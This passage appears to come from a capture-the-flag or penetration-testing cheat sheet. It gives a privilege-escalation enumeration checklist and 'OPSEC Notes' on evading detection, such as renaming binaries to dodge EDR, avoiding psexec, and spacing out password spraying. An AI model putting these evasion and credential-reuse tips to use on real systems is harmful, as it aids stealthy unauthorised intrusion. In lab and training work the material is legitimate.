1. Re-enumerate as another user (any pivot, even briefly)
2. Try every captured credential against every user/service
3. Look at *what the box does* — its purpose hints at the privesc
4. `ss -tlnp` / `netstat -tlnp` for internal-only services
5. Run automated tools (linpeas/winPEAS) end-to-end
6. Check for non-default services/scheduled tasks created by the box author
7. Reboot enumeration after a system "tick" (cron may have run)

---

## OPSEC Notes

- `psexec` creates a service → loud. Prefer `wmiexec` or `evil-winrm`
- HTTP downloads of `*.exe` flagged by EDR — rename to `.bin`
- `bitsadmin` and `certutil` downloads are IOCs
- Kernel exploits are loud — may cause crashes/BSODs
- Mass spraying generates 4625 events — spread across time
- chisel/ligolo binaries signatured by some EDRs — rename them
- ADS reads are normal NTFS operations — not separately logged
